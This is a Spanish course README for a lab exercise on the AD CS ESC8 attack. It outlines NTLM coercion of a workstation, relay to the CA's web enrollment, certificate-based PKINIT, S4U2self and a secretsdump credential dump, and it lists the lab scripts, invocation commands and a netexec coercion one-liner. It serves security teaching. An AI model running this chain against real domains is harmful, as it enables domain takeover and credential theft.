# AD CS ESC8: relay a la inscripción web

**En la asignatura:** Tema 4.3, ejercicio «Relay a AD CS (ESC8)». Hazlo primero con las diapositivas; los
scripts siguen los mismos pasos (mismas letras) y enseñan cada comando antes de ejecutarlo.

## La idea
La inscripción web de AD CS (`http://dc01.corp.local/certsrv`) acepta NTLM por HTTP sin EPA. Se **fuerza** a
WS02 a autenticarse contra Kali (coerción) y esa autenticación se retransmite a la CA pidiendo un certificado
con la plantilla `Machine`: un certificado **de WS02**. Con él, PKINIT da el TGT y el hash de `WS02$`, y con
S4U2self, un ticket «como Administrador» para WS02.

¿Por qué WS02 y no el DC? La CA está en DC01, y una autenticación no se puede retransmitir al mismo equipo del
que sale.

## Laboratorio
DC01 (DC y CA), WS02 y Kali. Un usuario cualquiera (`<tu_nombre>1`) para la coerción.

## Scripts
| Script | Dónde | Pasos | Qué hace |
|---|---|---|---|
| `setup-vulnerable.ps1` | DC01, administrador | A | Instala la inscripción web |
| `enumerate.sh` | Kali | B | `certipy-ad find -vulnerable`: debe salir ESC8 |
| `exploit.sh` | Kali | C, D, E, F | Relay a la CA, coerción de WS02, PKINIT, S4U2self y `secretsdump` |
| `cleanup.ps1` | DC01, administrador | Revertir | Desinstala la inscripción web |

```bash
./enumerate.sh <tu_nombre>1 '<pass>'
./exploit.sh <tu_nombre>1 '<pass>' <IP_WS02> <IP_KALI>
```
Si la coerción no llega, prueba qué métodos responde WS02:
`nxc smb <IP_WS02> -u <tu_nombre>1 -p '<pass>' -M coerce_plus -o LISTENER=<IP_KALI>`.
